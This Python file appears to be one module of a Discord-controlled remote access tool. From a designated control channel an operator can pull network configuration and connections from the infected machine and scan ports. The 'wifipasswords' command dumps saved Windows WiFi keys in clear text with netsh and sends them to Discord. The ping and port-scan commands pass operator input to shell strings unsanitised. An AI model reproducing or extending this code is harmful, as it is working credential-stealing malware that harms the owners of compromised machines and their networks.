"""
Network Commands - Cross Platform
"""

import os
import socket
import subprocess
import discord
from discord.ext import commands

from core.platform_detect import PLATFORM
from core.utils import Utils

class NetworkCommands(commands.Cog):
    def __init__(self, bot, channel_id):
        self.bot = bot
        self.channel_id = channel_id
    
    def is_control_channel(self, ctx):
        return ctx.channel.id == self.channel_id
    
    @commands.command(name='ipconfig', aliases=['ifconfig', 'ip'])
    async def ip_config(self, ctx):
        """Get network configuration"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            if PLATFORM.is_windows:
                output = subprocess.check_output('ipconfig /all', shell=True)
            else:
                # Try ip first, then ifconfig
                try:
                    output = subprocess.check_output(['ip', 'addr'], stderr=subprocess.DEVNULL)
                except:
                    output = subprocess.check_output(['ifconfig'], stderr=subprocess.DEVNULL)
            
            output = Utils.safe_decode(output)
            
            with open('network.txt', 'w', encoding='utf-8') as f:
                f.write(output)
            await ctx.send(file=discord.File('network.txt'))
            os.remove('network.txt')
            
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='ping')
    async def ping_host(self, ctx, host: str, count: int = 4):
        """Ping a host"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            if PLATFORM.is_windows:
                cmd = f'ping -n {count} {host}'
            else:
                cmd = f'ping -c {count} {host}'
            
            output = subprocess.check_output(cmd, shell=True, timeout=30)
            output = Utils.safe_decode(output)
            
            await ctx.send(f"```\n{output[:1900]}\n```")
            
        except subprocess.TimeoutExpired:
            await ctx.send("⏰ Ping timed out")
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='portscan', aliases=['scan'])
    async def port_scan(self, ctx, host: str, port_range: str = "1-1000"):
        """Scan ports on target"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            start, end = map(int, port_range.split('-'))
            await ctx.send(f"🔍 Scanning {host} ports {start}-{end}...")
            
            open_ports = []
            for port in range(start, min(end + 1, start + 200)):
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(0.5)
                    result = sock.connect_ex((host, port))
                    if result == 0:
                        open_ports.append(port)
                    sock.close()
                except:
                    pass
            
            if open_ports:
                await ctx.send(f"✅ Open ports on {host}:\n```{', '.join(map(str, open_ports))}```")
            else:
                await ctx.send(f"❌ No open ports found")
                
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='netstat', aliases=['connections'])
    async def netstat(self, ctx):
        """Show network connections"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            if PLATFORM.is_windows:
                output = subprocess.check_output('netstat -an', shell=True)
            else:
                output = subprocess.check_output(['netstat', '-tuln'], stderr=subprocess.DEVNULL)
            
            output = Utils.safe_decode(output)
            
            with open('netstat.txt', 'w', encoding='utf-8') as f:
                f.write(output)
            await ctx.send(file=discord.File('netstat.txt'))
            os.remove('netstat.txt')
            
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='wifipasswords', aliases=['wifipw'])
    async def wifi_passwords(self, ctx):
        """Get saved WiFi passwords (Windows only)"""
        if not self.is_control_channel(ctx):
            return
        
        if not PLATFORM.is_windows:
            await ctx.send("❌ WiFi password extraction only available on Windows")
            return
        
        try:
            import re
            
            profiles_data = subprocess.check_output(
                'netsh wlan show profiles',
                shell=True
            ).decode('utf-8', errors='ignore')
            
            profiles = re.findall(r"All User Profile\s*:\s*(.*)", profiles_data)
            
            output = "📶 **Saved WiFi Passwords**\n\n"
            
            for profile in profiles:
                profile = profile.strip()
                try:
                    password_data = subprocess.check_output(
                        f'netsh wlan show profile "{profile}" key=clear',
                        shell=True
                    ).decode('utf-8', errors='ignore')
                    
                    password_match = re.search(r"Key Content\s*:\s*(.*)", password_data)
                    password = password_match.group(1).strip() if password_match else "[No Password]"
                    
                    output += f"**{profile}**: `{password}`\n"
                except:
                    output += f"**{profile}**: `[Error]`\n"
            
            if len(output) > 1900:
                with open('wifi.txt', 'w', encoding='utf-8') as f:
                    f.write(output)
                await ctx.send(file=discord.File('wifi.txt'))
                os.remove('wifi.txt')
            else:
                await ctx.send(output)
                
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")

async def setup(bot, channel_id):
    await bot.add_cog(NetworkCommands(bot, channel_id))